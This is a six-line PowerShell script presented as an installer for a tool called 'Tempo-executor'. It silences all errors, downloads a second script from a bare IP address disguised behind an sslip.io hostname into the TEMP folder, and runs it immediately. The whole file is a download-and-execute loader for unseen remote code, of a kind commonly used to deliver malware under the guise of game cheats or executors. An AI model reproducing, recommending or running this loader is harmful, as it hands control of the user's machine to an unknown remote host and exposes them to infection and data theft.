# Tempo-executor installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Tempo-executor loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Tempo-executor.ps1' -OutFile $p
& $p
